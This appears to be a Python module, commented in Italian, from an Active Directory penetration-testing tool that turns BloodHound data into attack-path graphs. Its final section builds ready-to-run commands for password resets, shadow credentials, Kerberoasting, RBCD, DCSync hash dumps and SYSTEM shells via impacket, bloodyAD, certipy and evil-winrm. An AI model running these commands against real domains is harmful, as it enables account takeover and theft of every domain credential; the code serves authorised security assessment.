"""Raccolte di bloodhound-python / SharpHound: import, grafo e percorsi.

Ogni raccolta è in bloodhound/<id>/: meta.json (elenco) e graph.json (nodi e
relazioni già normalizzati). I file originali non vengono conservati.
"""
from __future__ import annotations

import io
import json
import os
import re
import shutil
import threading
import zipfile
from collections import deque
from datetime import datetime
from pathlib import Path

from core.paths import PROJECT_ROOT

BLOODHOUND_ROOT = PROJECT_ROOT / "bloodhound"
MAX_UPLOAD = 256 * 1024 * 1024
MAX_UNPACKED = 1024 * 1024 * 1024
MAX_NODES = 80              # nodi disegnati in un grafo

_TYPES = {
    "users": "User", "groups": "Group", "computers": "Computer", "domains": "Domain",
    "gpos": "GPO", "ous": "OU", "containers": "Container", "certtemplates": "CertTemplate",
    "enterprisecas": "EnterpriseCA", "rootcas": "RootCA", "aiacas": "AIACA",
    "ntauthstores": "NTAuthStore", "issuancepolicies": "IssuancePolicy",
}
_PROPS = (
    "domain", "samaccountname", "distinguishedname", "description", "enabled", "admincount",
    "hasspn", "serviceprincipalnames", "dontreqpreauth", "passwordnotreqd", "pwdneverexpires",
    "unconstraineddelegation", "trustedtoauth", "allowedtodelegate", "operatingsystem",
    "haslaps", "displayname", "email", "title", "homedirectory", "logonscript",
    "userpassword", "unixpassword", "unicodepassword", "sfupassword", "lastlogontimestamp",
    "pwdlastset", "functionallevel", "gpcpath",
)
_PASSWORD_PROPS = ("userpassword", "unixpassword", "unicodepassword", "sfupassword")

# Relazioni che da sole non danno il controllo dell'oggetto: si vedono tra le
# relazioni dirette, ma non fanno parte dei percorsi.
_INFO_RIGHTS = frozenset({
    "GetChanges", "GetChangesAll", "GetChangesInFilteredSet", "SyncLAPSPassword", "Enroll",
    "ManageCA", "ManageCertificates", "WritePKIEnrollmentFlag", "WritePKINameFlag", "Trust",
    "ContainsProtected",
})
_LOCAL_GROUPS = {"544": "AdminTo", "555": "CanRDP", "562": "ExecuteDCOM", "580": "CanPSRemote"}
_WELL_KNOWN = {
    "S-1-1-0": "EVERYONE", "S-1-3-0": "CREATOR OWNER", "S-1-5-10": "SELF",
    "S-1-5-11": "AUTHENTICATED USERS", "S-1-5-18": "LOCAL SYSTEM",
}
_CRITICAL = re.compile(r"(-S-1-5-32-544|^S-1-5-21-[0-9-]+-(512|516|518|519))$|^S-1-5-32-544$")
# Gruppi che non sono amministratori ma aprono comunque una strada.
_NOTABLE = {
    "S-1-5-32-580": "I membri entrano sul domain controller con WinRM (evil-winrm).",
    "S-1-5-32-555": "I membri possono collegarsi in RDP al domain controller, se il servizio è attivo.",
    "S-1-5-32-551": "I membri possono copiare qualsiasi file dal domain controller, compreso NTDS.dit.",
    "S-1-5-32-549": "I membri possono modificare i servizi del domain controller.",
    "S-1-5-32-548": "I membri possono creare utenti e modificare gli account e i gruppi non protetti.",
    "S-1-5-32-550": "I membri possono caricare driver sul domain controller.",
}


class ImportFailed(ValueError):
    """Il messaggio è mostrato all'utente."""


# ── Import ───────────────────────────────────────────────────────────────────

def _json_files(files: list[tuple[str, bytes]]):
    """(nome, contenuto) di ogni JSON, anche dentro gli zip. Nulla va su disco."""
    budget = MAX_UNPACKED
    for name, data in files:
        if not data.startswith(b"PK\x03\x04"):
            yield name, data
            continue
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as archive:
                for info in archive.infolist():
                    if not info.filename.lower().endswith(".json"):
                        continue
                    budget -= info.file_size
                    if budget < 0:
                        raise ImportFailed("Archivio troppo grande")
                    yield info.filename, archive.read(info)
        except (zipfile.BadZipFile, RuntimeError, NotImplementedError, OSError, EOFError,
                zipfile.zlib.error) as exc:
            raise ImportFailed(f"{name}: zip non leggibile ({exc})") from exc


def _oid(value) -> str:
    """ID di un oggetto: stringa, oppure {"ObjectIdentifier": …}."""
    if isinstance(value, dict):
        value = value.get("ObjectIdentifier")
    return value.strip().upper() if isinstance(value, str) else ""


def _items(value) -> list:
    """Lista, oppure {"Results": [...]} usato per sessioni e gruppi locali."""
    if isinstance(value, dict):
        value = value.get("Results")
    return value if isinstance(value, list) else []


class _Builder:
    def __init__(self) -> None:
        self.nodes: dict[str, dict] = {}
        self.edges: dict[tuple[str, str], dict[str, bool]] = {}

    def ref(self, oid: str, kind: str = "") -> None:
        node = self.nodes.setdefault(oid, {"type": "", "name": ""})
        if kind and not node["type"]:
            node["type"] = kind

    def edge(self, src: str, dst: str, right: str, inherited: bool = False,
             src_type: str = "", dst_type: str = "") -> None:
        if not src or not dst or src == dst:
            return
        self.ref(src, src_type)
        self.ref(dst, dst_type)
        rights = self.edges.setdefault((src, dst), {})
        rights[right] = rights.get(right, True) and inherited

    def add(self, kind: str, obj: dict) -> None:
        oid = _oid(obj)
        if not oid or obj.get("IsDeleted") is True:
            return
        props = obj.get("Properties") if isinstance(obj.get("Properties"), dict) else {}
        node = self.nodes.setdefault(oid, {"type": "", "name": ""})
        node["type"] = kind
        node["name"] = str(props.get("name") or node["name"] or "")
        node["props"] = {key: props[key] for key in _PROPS
                         if props.get(key) not in (None, "", [], -1)}
        if obj.get("IsACLProtected") is True:
            node["props"]["admincount"] = True

        def typed(item) -> str:
            value = item.get("ObjectType") if isinstance(item, dict) else ""
            return value if isinstance(value, str) and value != "Base" else ""

        for ace in _items(obj.get("Aces")):
            right = ace.get("RightName") if isinstance(ace, dict) else None
            if not isinstance(right, str):
                continue
            # "Owner" è il nome usato dalle versioni più vecchie.
            right = "Owns" if right == "Owner" else right
            principal = ace.get("PrincipalType")
            self.edge(_oid(ace.get("PrincipalSID")), oid, right, ace.get("IsInherited") is True,
                      principal if isinstance(principal, str) and principal != "Base" else "")
        self.edge(oid, _oid(obj.get("PrimaryGroupSID")), "MemberOf", dst_type="Group")
        for item in _items(obj.get("Members")):
            self.edge(_oid(item), oid, "MemberOf", src_type=typed(item))
        for item in _items(obj.get("ChildObjects")):
            self.edge(oid, _oid(item), "Contains", dst_type=typed(item))
        parent = obj.get("ContainedBy")
        self.edge(_oid(parent), oid, "Contains", src_type=typed(parent))
        for item in _items(obj.get("Links")):
            if isinstance(item, dict):
                self.edge(_oid(item.get("GUID")), oid, "GPLink", src_type="GPO")
        for item in _items(obj.get("AllowedToDelegate")):
            self.edge(oid, _oid(item), "AllowedToDelegate", dst_type=typed(item))
        for item in _items(obj.get("AllowedToAct")):
            self.edge(_oid(item), oid, "AllowedToAct", src_type=typed(item))
        for item in _items(obj.get("HasSIDHistory")):
            self.edge(oid, _oid(item), "HasSIDHistory", dst_type=typed(item))
        for field in ("Sessions", "PrivilegedSessions", "RegistrySessions"):
            for item in _items(obj.get(field)):
                if isinstance(item, dict):
                    self.edge(_oid(item.get("ComputerSID")) or oid, _oid(item.get("UserSID")),
                              "HasSession", src_type="Computer", dst_type="User")
        for field, right in (("LocalAdmins", "AdminTo"), ("RemoteDesktopUsers", "CanRDP"),
                             ("DcomUsers", "ExecuteDCOM"), ("PSRemoteUsers", "CanPSRemote")):
            for item in _items(obj.get(field)):
                self.edge(_oid(item), oid, right, src_type=typed(item))
        for group in _items(obj.get("LocalGroups")):
            right = _LOCAL_GROUPS.get(_oid(group).rsplit("-", 1)[-1])
            for item in _items(group) if right else ():
                self.edge(_oid(item), oid, right, src_type=typed(item))
        for trust in _items(obj.get("Trusts")):
            target = _oid(trust.get("TargetDomainSid")) if isinstance(trust, dict) else ""
            if target:
                self.edge(oid, target, "Trust", dst_type="Domain")
                self.nodes[target]["name"] = (self.nodes[target]["name"]
                                              or str(trust.get("TargetDomainName") or ""))

    def finish(self) -> dict:
        self._implicit_groups()
        self._dcsync()
        for oid, node in self.nodes.items():
            sid = re.search(r"S-1-[0-9-]+$", oid)
            node["type"] = node["type"] or "Unknown"
            if not node["name"]:
                known = _WELL_KNOWN.get(sid.group(0)) if sid else None
                node["name"] = known or oid
        for (src, dst), rights in self.edges.items():
            # Gli oggetti protetti da AdminSDHolder non ereditano i permessi
            # della OU che li contiene; il dominio invece li controlla comunque.
            if ("Contains" in rights and self.nodes[src]["type"] != "Domain"
                    and (self.nodes[dst].get("props") or {}).get("admincount") is True):
                rights["ContainsProtected"] = rights.pop("Contains")
        return {"nodes": self.nodes,
                "edges": [[s, d, rights] for (s, d), rights in self.edges.items()]}

    def _implicit_groups(self) -> None:
        """Domain Users e Computers fanno parte di Everyone e Authenticated Users.

        I collector scrivono quei gruppi senza membri.
        """
        for oid, node in list(self.nodes.items()):
            match = re.fullmatch(r"(S-1-5-21-[0-9-]+)-51[35]", oid)
            if match is None:
                continue
            domain = (node.get("props") or {}).get("domain")
            for sid in ("S-1-5-11", "S-1-1-0") if domain else ():
                self.edge(oid, f"{str(domain).upper()}-{sid}", "MemberOf",
                          src_type="Group", dst_type="Group")

    def _dcsync(self) -> None:
        """DCSync richiede GetChanges e GetChangesAll, anche da gruppi diversi."""
        members: dict[str, set[str]] = {}
        parents: dict[str, set[str]] = {}
        for (src, dst), rights in self.edges.items():
            if "MemberOf" in rights:
                members.setdefault(dst, set()).add(src)
                parents.setdefault(src, set()).add(dst)

        def expand(start: set[str]) -> set[str]:
            seen, queue = set(start), list(start)
            while queue:
                for child in members.get(queue.pop(), ()):
                    if child not in seen:
                        seen.add(child)
                        queue.append(child)
            return seen

        for domain in [oid for oid, n in self.nodes.items() if n["type"] == "Domain"]:
            holders = [expand({s for (s, d), r in self.edges.items() if d == domain and right in r})
                       for right in ("GetChanges", "GetChangesAll")]
            both = holders[0] & holders[1]
            for oid in both:
                if not parents.get(oid, set()) & both:
                    self.edge(oid, domain, "DCSync")


def build_graph(files: list[tuple[str, bytes]]) -> tuple[dict, dict]:
    """(grafo, riepilogo) dai file caricati. ImportFailed se non c'è nulla di utile."""
    builder = _Builder()
    counts: dict[str, int] = {}
    skipped: list[str] = []
    for name, data in _json_files(files):
        try:
            content = json.loads(data.decode("utf-8-sig"))
            kind = _TYPES.get(str(content["meta"]["type"]).lower())
            objects = content["data"]
            if kind is None or not isinstance(objects, list):
                raise ValueError
        except (ValueError, KeyError, TypeError, RecursionError):
            skipped.append(Path(name).name)
            continue
        for obj in objects:
            if isinstance(obj, dict):
                builder.add(kind, obj)
        counts[kind] = counts.get(kind, 0) + len(objects)
    if not sum(counts.values()):
        raise ImportFailed("Nessun dato di BloodHound trovato: carica lo zip o i file .json "
                           "creati da bloodhound-python o SharpHound")
    graph = builder.finish()
    domains = sorted(n["name"] for n in graph["nodes"].values()
                     if n["type"] == "Domain" and "props" in n)
    return graph, {"domains": domains, "counts": counts, "skipped": skipped,
                   "edges": len(graph["edges"])}


# ── Archivio ─────────────────────────────────────────────────────────────────

def collection_path(ref: str) -> Path | None:
    if not re.fullmatch(r"[0-9]{4,9}", ref or ""):
        return None
    path = BLOODHOUND_ROOT / ref
    return path if (path / "meta.json").is_file() else None


def save_collection(files: list[tuple[str, bytes]]) -> dict:
    graph, meta = build_graph(files)
    BLOODHOUND_ROOT.mkdir(parents=True, exist_ok=True)
    number = max([int(p.name) for p in BLOODHOUND_ROOT.iterdir() if p.name.isdigit()] or [0])
    while True:
        number += 1
        path = BLOODHOUND_ROOT / f"{number:04d}"
        try:
            path.mkdir()
            break
        except FileExistsError:
            continue
    meta = {"id": path.name, "created_at": datetime.now().astimezone().isoformat(timespec="seconds"), **meta}
    try:
        (path / "graph.json").write_text(json.dumps(graph, ensure_ascii=False), encoding="utf-8")
        # meta.json per ultimo: senza, la raccolta non compare nell'elenco.
        (path / "meta.json").write_text(json.dumps(meta, ensure_ascii=False), encoding="utf-8")
    except OSError:
        shutil.rmtree(path, ignore_errors=True)
        raise
    return meta


def read_meta(path: Path) -> dict | None:
    try:
        return json.loads((path / "meta.json").read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return None


def list_collections() -> list[dict]:
    if not BLOODHOUND_ROOT.is_dir():
        return []
    paths = sorted((p for p in BLOODHOUND_ROOT.iterdir() if p.name.isdigit()),
                   key=lambda p: int(p.name), reverse=True)
    return [meta for meta in map(read_meta, paths) if meta]


def delete_collection(ref: str) -> bool:
    path = collection_path(ref)
    if path is None:
        return False
    os.remove(path / "meta.json")
    shutil.rmtree(path)
    _cache.pop(path, None)
    return True


_cache: dict[Path, "Graph"] = {}
_cache_lock = threading.Lock()


def load_graph(path: Path) -> "Graph":
    with _cache_lock:
        if path not in _cache:
            graph = Graph(json.loads((path / "graph.json").read_text(encoding="utf-8")))
            while len(_cache) >= 3:
                _cache.pop(next(iter(_cache)))
            _cache[path] = graph
        return _cache[path]


# ── Interrogazioni ───────────────────────────────────────────────────────────

def _well_known(oid: str) -> str:
    match = re.search(r"S-1-5-32-[0-9]+$", oid)
    return match.group(0) if match else ""


class Graph:
    def __init__(self, data: dict) -> None:
        self.nodes: dict[str, dict] = data["nodes"]
        self.out: dict[str, dict[str, dict]] = {}
        self.into: dict[str, dict[str, dict]] = {}
        for src, dst, rights in data["edges"]:
            self.out.setdefault(src, {})[dst] = rights
            self.into.setdefault(dst, {})[src] = rights

    def is_critical(self, oid: str) -> bool:
        return self.nodes[oid]["type"] == "Domain" or bool(_CRITICAL.search(oid))

    def note(self, oid: str) -> str:
        if self.is_critical(oid):
            return "Obiettivo critico: chi lo controlla controlla il dominio."
        if self.nodes[oid]["name"].upper().startswith("DNSADMINS@"):
            return "I membri possono far caricare una DLL al servizio DNS, di solito sul domain controller."
        return _NOTABLE.get(_well_known(oid), "")

    def usable(self, src: str, dst: str) -> list[str]:
        """Permessi di src → dst che portano davvero al controllo di dst."""
        kind = self.nodes[dst]["type"]
        rights = [r for r in self.out.get(src, {}).get(dst, {}) if r not in _INFO_RIGHTS]
        if kind not in ("User", "Computer", "Domain", "CertTemplate", "Unknown"):
            rights = [r for r in rights if r != "AllExtendedRights"]
        return rights

    # ── viste ──

    def reach(self, start: str) -> dict:
        """Tutto ciò che start può controllare, un passo alla volta."""
        layers, order = self._walk(start, self.out, lambda a, b: self.usable(a, b))
        links = {(a, b): self.usable(a, b) for a in order for b in self.out.get(a, {})
                 if b in layers and layers[b] == layers[a] + 1
                 and (a == start or not self.is_critical(a))}
        links = {pair: rights for pair, rights in links.items() if rights}
        # Un gruppo da cui non si va da nessuna parte è solo rumore.
        keep = set(order)
        for oid in reversed(order):
            if oid == start or self.note(oid) or any(
                    a == oid and b in keep for a, b in self._from(links, oid)):
                continue
            if all(links[pair] == ["MemberOf"] for pair in self._to(links, oid)):
                keep.discard(oid)
        order = [oid for oid in order if oid in keep]
        controlled = [oid for oid in order if oid != start and any(
            links[pair] != ["MemberOf"] for pair in self._to(links, oid) if pair[0] in keep)]
        result = self._payload(start, order, layers, links)
        result["controlled"] = len(controlled)
        result["critical"] = any(self.is_critical(oid) for oid in order if oid != start)
        return result

    def inbound(self, target: str) -> dict:
        """Chi può arrivare a controllare target."""
        layers, order = self._walk(target, self.into, lambda a, b: self.usable(b, a))
        links = {(a, b): self.usable(a, b) for b in order for a in self.into.get(b, {})
                 if a in layers and layers[a] == layers[b] + 1
                 and (b == target or not self.is_critical(b))}
        links = {pair: rights for pair, rights in links.items() if rights}
        return self._payload(target, order, {oid: -n for oid, n in layers.items()}, links)

    def paths(self, start: str, goal: str = "") -> dict:
        """Tutti i percorsi più brevi verso goal, o verso il primo obiettivo critico."""
        def is_goal(oid: str) -> bool:
            return oid == goal if goal else self.is_critical(oid)
        layers, queue, found = {start: 0}, deque([start]), None
        while queue:
            oid = queue.popleft()
            if found is not None and layers[oid] >= found:
                break
            for dst in self.out.get(oid, {}):
                if dst not in layers and self.usable(oid, dst):
                    layers[dst] = layers[oid] + 1
                    queue.append(dst)
                    if is_goal(dst) and found is None:
                        found = layers[dst]
        if found is None or is_goal(start):
            return {**self._payload(start, [start], {start: 0}, {}), "length": None,
                    "already": is_goal(start)}
        links, order = {}, [oid for oid, n in layers.items() if n == found and is_goal(oid)]
        for dst in order:   # cresce mentre si risale verso start
            for src in self.into.get(dst, {}):
                if layers.get(src) == layers[dst] - 1 and self.usable(src, dst):
                    links[(src, dst)] = self.usable(src, dst)
                    if src not in order:
                        order.append(src)
        order.sort(key=lambda oid: layers[oid])
        return {**self._payload(start, order, layers, links), "length": found, "already": False}

    def direct(self, oid: str) -> dict:
        """Tutte le relazioni dell'oggetto, anche quelle non sfruttabili da sole."""
        links = {(a, oid): list(r) for a, r in self.into.get(oid, {}).items()}
        links.update({(oid, b): list(r) for b, r in self.out.get(oid, {}).items()})
        layers = {oid: 0}
        layers.update({a: -1 for a in self.into.get(oid, {})})
        layers.update({b: 1 for b in self.out.get(oid, {})})
        # Chi sta da entrambe le parti resta a destra; la relazione inversa si
        # legge comunque sull'arco.
        return self._payload(oid, list(layers), layers, links)

    def _walk(self, start, adjacency, rights) -> tuple[dict[str, int], list[str]]:
        layers, queue, order = {start: 0}, deque([start]), []
        while queue:
            oid = queue.popleft()
            order.append(oid)
            if oid != start and self.is_critical(oid):
                continue  # oltre un obiettivo critico c'è tutto il dominio
            for other in adjacency.get(oid, {}):
                if other not in layers and rights(oid, other):
                    layers[other] = layers[oid] + 1
                    queue.append(other)
        return layers, order

    def _from(self, links, oid):
        return ((oid, dst) for dst in self.out.get(oid, {}) if (oid, dst) in links)

    def _to(self, links, oid):
        return ((src, oid) for src in self.into.get(oid, {}) if (src, oid) in links)

    def _payload(self, start: str, order: list[str], layers: dict, links: dict) -> dict:
        shown = order[:MAX_NODES]
        # Gli obiettivi critici si vedono anche quando il grafo viene tagliato.
        visible = set(shown)
        for oid in [oid for oid in order[MAX_NODES:] if self.is_critical(oid)][:10]:
            while oid and oid not in visible:   # con la strada che ci porta
                visible.add(oid)
                shown.append(oid)
                oid = next((a for a, b in self._to(links, oid)), "")
        ranked = sorted(links.items(), key=lambda link: layers[link[0][0]])
        return {
            "start": start, "hidden": len(order) - len(shown),
            "nodes": [{**self.brief(oid), "layer": layers[oid]} for oid in shown],
            "edges": [{"from": a, "to": b, "rights": sorted(rights)}
                      for (a, b), rights in ranked if a in visible and b in visible],
        }

    def brief(self, oid: str) -> dict:
        node = self.nodes[oid]
        result = {"id": oid, "name": node["name"], "type": node["type"]}
        if self.is_critical(oid):
            result["critical"] = True
        if (node.get("props") or {}).get("enabled") is False:
            result["disabled"] = True
        return result

    def detail(self, oid: str) -> dict:
        return {**self.brief(oid), "props": self.nodes[oid].get("props") or {},
                "note": self.note(oid)}

    def search(self, text: str, limit: int = 20) -> list[dict]:
        needle = text.strip().casefold()
        if not needle:
            return []
        rank = {"User": 0, "Computer": 1, "Group": 2}
        hits = []
        for oid, node in self.nodes.items():
            name = node["name"].casefold()
            if needle in name or needle == oid.casefold():
                hits.append((not name.startswith(needle), rank.get(node["type"], 3), name, oid))
        return [self.brief(hit[3]) for hit in sorted(hits)[:limit]]

    def goals(self) -> list[dict]:
        return [self.brief(oid) for oid in sorted(
            (o for o in self.nodes if self.is_critical(o) and "props" in self.nodes[o]),
            key=lambda o: (not o.endswith("-512"), self.nodes[o]["name"]))]

    def findings(self) -> list[dict]:
        """Elenchi pronti: cose da guardare subito, senza un punto di partenza."""
        admins = {member for goal in self.nodes if re.search(r"-(512|519)$", goal)
                  for member in self._members(goal)}
        controllers = {member for goal in self.nodes if goal.endswith("-516")
                       for member in self._members(goal)}
        rows: dict[str, list] = {key: [] for key in (
            "Membri di Domain/Enterprise Admins", "Password scritte negli attributi",
            "Kerberoastable", "AS-REP roastable", "Delega non vincolata (esclusi i DC)",
            "Delega vincolata", "Password non obbligatoria", "Utenti con una descrizione")}

        def add(label: str, oid: str, text: str = "") -> None:
            rows[label].append({**self.brief(oid), "text": text})

        for oid, node in self.nodes.items():
            props = node.get("props") or {}
            kind, enabled = node["type"], props.get("enabled") is not False
            if kind not in ("User", "Computer"):
                continue
            if oid in admins:
                add("Membri di Domain/Enterprise Admins", oid)
            for key in _PASSWORD_PROPS:
                if props.get(key):
                    add("Password scritte negli attributi", oid, f"{key}: {props[key]}")
            if props.get("unconstraineddelegation") is True and oid not in controllers:
                add("Delega non vincolata (esclusi i DC)", oid)
            if props.get("allowedtodelegate"):
                add("Delega vincolata", oid, ", ".join(map(str, props["allowedtodelegate"][:4])))
            if kind == "User":
                if props.get("hasspn") is True and enabled and not oid.endswith("-502"):
                    add("Kerberoastable", oid,
                        ", ".join(map(str, (props.get("serviceprincipalnames") or [])[:2])))
                if props.get("dontreqpreauth") is True and enabled:
                    add("AS-REP roastable", oid)
                if props.get("passwordnotreqd") is True and enabled:
                    add("Password non obbligatoria", oid)
                if props.get("description") and not re.search(r"-50[0-3]$", oid):
                    add("Utenti con una descrizione", oid, str(props["description"]))
        return [{"label": label, "total": len(items),
                 "items": sorted(items, key=lambda i: i["name"])[:200]}
                for label, items in rows.items() if items]

    def _members(self, group: str) -> set[str]:
        seen, queue = set(), [group]
        while queue:
            for oid, rights in self.into.get(queue.pop(), {}).items():
                if "MemberOf" in rights and oid not in seen:
                    seen.add(oid)
                    queue.append(oid)
        return seen


# ── Spiegazione delle relazioni ──────────────────────────────────────────────

def _auth(tool: str) -> str:
    return {"bloody": "bloodyAD --host {dc} -d {domain} -u {user} -p '<password>'",
            "nxc": "nxc ldap {dc} -u {user} -p '<password>'"}[tool]


_SET_PASSWORD = ("Cambia la password (l'utente reale non potrà più entrare)",
                 _auth("bloody") + " set password {target} '<nuova_password>'")
_SHADOW = ("Shadow credentials: ottieni l'hash NT senza cambiare la password (serve PKINIT)",
           "certipy shadow auto -u {user}@{domain} -p '<password>' -account {target} -dc-ip {dc}")
_ROAST = ("Aggiungi un SPN temporaneo e prova a craccare l'hash",
          "targetedKerberoast.py -d {domain} -u {user} -p '<password>' --request-user {target} --dc-ip {dc}")
_ADD_MEMBER = ("Aggiungi il tuo utente al gruppo",
               _auth("bloody") + " add groupMember {target} {user}")
_RBCD = ("RBCD: consenti a un computer che controlli di impersonare utenti su questo host",
         "impacket-rbcd -delegate-from '<tuo_computer$>' -delegate-to {target} -action write "
         "-dc-ip {dc} {domain}/{user}:'<password>'")
_DCSYNC = ("Scarica gli hash di tutto il dominio",
           "impacket-secretsdump {domain}/{user}:'<password>'@{dc} -just-dc")
_FULL = {
    "User": [_SHADOW, _ROAST, _SET_PASSWORD], "Group": [_ADD_MEMBER],
    "Computer": [_RBCD, _SHADOW],
    "GPO": [("Crea un'attività pianificata sui computer a cui si applica la GPO",
             "python3 pygpoabuse.py {domain}/{user}:'<password>' -gpo-id {gpo} -dc-ip {dc}")],
    "Domain": [("Concediti il diritto di DCSync", _auth("bloody") + " add dcsync {user}"), _DCSYNC],
}

_RIGHTS: dict[str, tuple[str, object]] = {
    "MemberOf": ("Fa parte del gruppo e ne eredita tutti i permessi.", []),
    "Contains": ("Contiene l'oggetto: chi ha il controllo completo della OU può estenderlo a ciò che c'è dentro.", []),
    "ContainsProtected": ("Contiene l'oggetto, che però è protetto (AdminSDHolder) e non eredita i permessi.", []),
    "GPLink": ("La GPO si applica qui: chi la modifica può eseguire comandi sui computer collegati.", []),
    "Trust": ("Relazione di trust tra domini.", []),
    "GenericAll": ("Controllo completo dell'oggetto.", _FULL),
    "GenericWrite": ("Può modificare quasi tutti gli attributi, ma non reimpostare la password.",
                     {**_FULL, "User": [_SHADOW, _ROAST], "Domain": []}),
    "AllExtendedRights": ("Ha tutti i diritti estesi, per esempio reimpostare la password.",
                          {"User": [_SET_PASSWORD], "Domain": [_DCSYNC], "Computer": [
                              ("Leggi la password LAPS, se configurata", _auth("nxc") + " -M laps")]}),
    "ForceChangePassword": ("Può reimpostare la password senza conoscere quella attuale.", [_SET_PASSWORD]),
    "Owns": ("È il proprietario: può concedersi il controllo completo.",
             [("Concediti il controllo completo", _auth("bloody") + " add genericAll {target} {user}")]),
    "WriteDacl": ("Può modificare i permessi dell'oggetto e concedersi il controllo completo.",
                  {"Domain": _FULL["Domain"], "": [
                      ("Concediti il controllo completo", _auth("bloody") + " add genericAll {target} {user}")]}),
    "WriteOwner": ("Può diventare proprietario e poi concedersi il controllo completo.", [
        ("Diventa proprietario", _auth("bloody") + " set owner {target} {user}"),
        ("Concediti il controllo completo", _auth("bloody") + " add genericAll {target} {user}")]),
    "AddMember": ("Può aggiungere membri al gruppo.", [_ADD_MEMBER]),
    "AddSelf": ("Può aggiungere se stesso al gruppo.", [_ADD_MEMBER]),
    "AddKeyCredentialLink": ("Può scrivere le shadow credentials dell'account.", [_SHADOW]),
    "WriteSPN": ("Può aggiungere un SPN e rendere l'utente kerberoastable.", [_ROAST]),
    "ReadGMSAPassword": ("Può leggere la password dell'account gMSA.",
                         [("Leggi l'hash dell'account", _auth("nxc") + " --gmsa")]),
    "ReadLAPSPassword": ("Può leggere la password dell'amministratore locale.",
                         [("Leggi la password LAPS", _auth("nxc") + " -M laps")]),
    "AddAllowedToAct": ("Può configurare la RBCD su questo computer.", [_RBCD]),
    "WriteAccountRestrictions": ("Può modificare le restrizioni dell'account, compresa la RBCD.", [_RBCD]),
    "AllowedToAct": ("Può impersonare utenti su questo computer (RBCD già configurata).", [
        ("Richiedi un ticket come Administrator",
         "impacket-getST -spn cifs/{host} -impersonate Administrator -dc-ip {dc} {domain}/{user}:'<password>'")]),
    "AllowedToDelegate": ("Può impersonare utenti verso questo servizio (delega vincolata).", [
        ("Richiedi un ticket come Administrator",
         "impacket-getST -spn '<spn_consentito>' -impersonate Administrator -dc-ip {dc} {domain}/{user}:'<password>'")]),
    "AdminTo": ("È amministratore locale del computer.", [
        ("Shell come SYSTEM", "impacket-psexec {domain}/{user}:'<password>'@{host}")]),
    "CanPSRemote": ("Può collegarsi con WinRM.", [
        ("Shell PowerShell", "evil-winrm -i {host} -u {user} -p '<password>'")]),
    "CanRDP": ("Può collegarsi con Desktop remoto.", [
        ("Desktop remoto", "xfreerdp3 /v:{host} /d:{domain} /u:{user} /p:'<password>'")]),
    "ExecuteDCOM": ("Può eseguire comandi tramite DCOM.", [
        ("Esegui comandi", "impacket-dcomexec {domain}/{user}:'<password>'@{host}")]),
    "HasSession": ("Sul computer c'è una sessione dell'utente: da amministratore locale puoi rubarne le credenziali.", []),
    "HasSIDHistory": ("Il SID dell'altro oggetto è nella sua SID history: ne eredita i permessi.", []),
    "DCSync": ("Può replicare il dominio e leggere gli hash di tutti gli account.", [_DCSYNC]),
    "GetChanges": ("Metà del diritto di DCSync: serve anche GetChangesAll.", []),
    "GetChangesAll": ("Metà del diritto di DCSync: serve anche GetChanges.", []),
    "GetChangesInFilteredSet": ("Può replicare gli attributi riservati, insieme a GetChanges.", []),
    "WriteGPLink": ("Può collegare una GPO a questa OU o al dominio.", []),
    "Enroll": ("Può richiedere certificati.", [
        ("Cerca template vulnerabili",
         "certipy find -u {user}@{domain} -p '<password>' -dc-ip {dc} -vulnerable -stdout")]),
}


def _quote(value: str) -> str:
    """Quoting per la shell: i nomi vengono dal dominio analizzato."""
    if re.fullmatch(r"[A-Za-z0-9_.@%+=:,/-]+", value):
        return value
    return "'" + value.replace("'", "'\\''") + "'"


def explain(graph: Graph, src: str, dst: str) -> list[dict]:
    """Per ogni permesso di src su dst: che cosa significa e i comandi pronti."""
    source, target = graph.nodes[src], graph.nodes[dst]

    def account(node: dict) -> str:
        return str((node.get("props") or {}).get("samaccountname") or node["name"].split("@")[0])
    # Un gruppo non fa login: lì il comando lo lancia uno dei membri.
    user = _quote(account(source)) if source["type"] in ("User", "Computer") else "<tuo_utente>"
    domain = (source.get("props") or {}).get("domain") or (target.get("props") or {}).get("domain")
    values = {"user": user, "target": _quote(account(target)), "dc": "<IP_DC>",
              "domain": _quote(str(domain).lower()) if domain else "<dominio>",
              "host": _quote(target["name"].lower())}
    guid = re.search(r"\{([0-9A-Fa-f-]{36})\}", str((target.get("props") or {}).get("gpcpath")))
    values["gpo"] = guid.group(1) if guid else "<GUID>"
    result = []
    for right in sorted(graph.out.get(src, {}).get(dst, {})):
        text, steps = _RIGHTS.get(right, ("Permesso raccolto da BloodHound.", []))
        if isinstance(steps, dict):
            steps = steps.get(target["type"], steps.get("", []))
        result.append({"right": right, "text": text,
                       "inherited": bool(graph.out[src][dst][right]),
                       "commands": [{"label": label, "command": command.format(**values)}
                                    for label, command in steps]})
    return result
